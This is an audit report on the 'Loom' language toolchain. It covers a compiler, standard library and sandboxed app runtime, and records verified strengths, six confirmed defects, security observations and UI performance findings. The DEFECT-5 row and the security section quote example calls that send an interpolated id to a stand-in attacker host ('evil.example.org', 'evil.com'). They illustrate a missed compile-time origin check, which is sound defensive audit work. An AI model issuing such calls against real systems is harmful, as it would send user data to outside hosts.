# Loom Phase 2.5 — Independent Quality & Correctness Audit

> **Baseline Audited:** Branch `rebirth`, post-Phase 2 (`49/49` Loom tests, `180/189` repo tests, `0` TS errors, production build passing).
> **Scope:** Adversarial review of `packages/lang-core/`, `packages/lang-stdlib/`, `packages/lang-codegen-js/`, `packages/lang-target-toolbox/`, and `packages/lang-examples/`.

---

## 1. Verified Strengths (Confirmed in Code)

1. **Strict Architectural Isolation**: Verified zero imports of `src/` inside `packages/lang-core`, `packages/lang-stdlib`, and `packages/lang-codegen-js`.
2. **Real Sandbox & Security Preservation**: `SANDBOX_CSP` (`connect-src 'none'`, `script-src 'unsafe-inline'`), `HostBridge` RPC permission enforcement, `SYSTEM_ONLY_PERMISSIONS` guards (`E403`), reserved `com.toolbox.*` ID guard (`E404`), and canonical SHA-256 `.tbapp` verification are intact and unweakened.
3. **Identifier Hygiene**: User bindings named `window`, `Object`, `Error`, `Promise`, `Map`, `Set`, `Array`, `eval`, `self` are deterministically mangled to `__u_<name>`.
4. **Dual Main/Worker Tree Shaking**: `HirProgram` separates `reachableStdSymbols` and `workerReachableStdSymbols`, keeping all four reference `.tbapp` packages under `47 KB` (`< 4.5%` of Toolbox's 1 MiB source cap) and compiling in `2–6 ms`.
5. **LIFO `defer` & Sentinel-Free `?`**: `defer` lowers to nested `try/finally` and `?` lowers to explicit early-return statements, composing cleanly across nested blocks, `match` arms, and `return`.

---

## 2. Confirmed Defects Discovered

| ID | Severity | Subsystem | Confirmed Defect |
| --- | --- | --- | --- |
| **DEFECT-1** | **Critical** | `std/ui` (`ui-runtime.ts`) | `std/ui.derived` permanently called `srcSub.dispose()` when `listeners.size === 0`. Because `mount_app` clears and re-subscribes on every re-render, any `Derived<T>` silently stopped updating after the **first** re-render. |
| **DEFECT-2** | **Critical** | Type Checker (`checker.ts`) | `AssignStmt` fell through without mutability or type checking for non-identifier targets: `rec.field = v` (mutating frozen records) and `readonly_list[0] = v` (mutating read-only `List<T>`) compiled with zero diagnostics and crashed at runtime under `"use strict"`. |
| **DEFECT-3** | **High** | Type Checker (`checker.ts`) | Non-`Void` functions with empty bodies or missing return paths (e.g. `fn f() -> Int { let x = 1 }` or `if flag { return 1 }` without `else`) compiled with zero diagnostics and returned `undefined`. |
| **DEFECT-4** | **High** | Type Checker (`checker.ts`) | Generic `CallExpr` ignored explicit `expr.typeArgs` and expected return types (`let items: ui.State<List<Item>> = ui.state([])`), forcing awkward placeholder elements (`DF-06`). |
| **DEFECT-5** | **Medium** | Security / Origin Audit (`checker.ts`) | `net.get("https://evil.example.org/${id}")` used a `TemplateExpr` rather than a `TextLiteral`, skipping compile-time `E408` origin checking (runtime `HostBridge` still blocked it, so no runtime bypass occurred, but static feedback was missed). |
| **DEFECT-6** | **Medium** | `std/text` (`runtime.ts`) | `text.truncate("hello", 0)` and `text.truncate("hello", 2)` returned `"..."` (3 chars), exceeding `maxLen`. |

---

## 3. Security Audit Observations

* **No Runtime Permission Bypass Found**: Even if a compiled Loom app uses dynamic strings for `net.get(var_url)` or attempts to access ungranted APIs, `HostBridge` enforces manifest permissions, HTTPS allowlist, 25s timeout, 2 MiB response limit, and 60 RPC/sec rate limiting at runtime.
* **Compile-Time Improvement**: Fixing **DEFECT-5** now catches unlisted origins in static template prefixes (`"https://evil.com/${id}"`) before packaging.
* **Static Analysis Boundary (Documented)**: Fully dynamic URLs (`let u = user_input; net.get(u)`) still infer the `network` permission and require `allow_origins`, while exact host validation occurs at runtime in `HostBridge`.

---

## 4. UI Runtime & Large-List Performance Findings

* **Stress Test Result**: Rendering and reactively updating a 500-item `ui.each` list completes well within interactive budgets in jsdom (`< 500 ms` total including jsdom DOM construction).
* **Recommendation**: Full-subtree replacement with active-element focus preservation is **sufficient for Phase 2–3 productivity workloads** (5–500 items). Introducing a complex Virtual DOM now is unjustified; keyed reconciliation (`ui.each_keyed`) remains appropriately deferred until real applications exceed ~1,000 live rows.

---

## 5. Deferred Improvements (Tracked for Phase 3+)

1. **`DF-07` (`Result` Combinators)**: Keep `std/result` combinators (`map`, `and_then`, `unwrap_or`) in Phase 3 rather than expanding stdlib during Phase 2.5.
2. **Dynamic URL Runtime Warnings**: Optionally emit a non-blocking compiler warning when `toolbox/net` receives a non-literal URL.
3. **Keyed Reconciliation (`DF-09`)**: Revisit if apps exceed 1,000 live list rows.
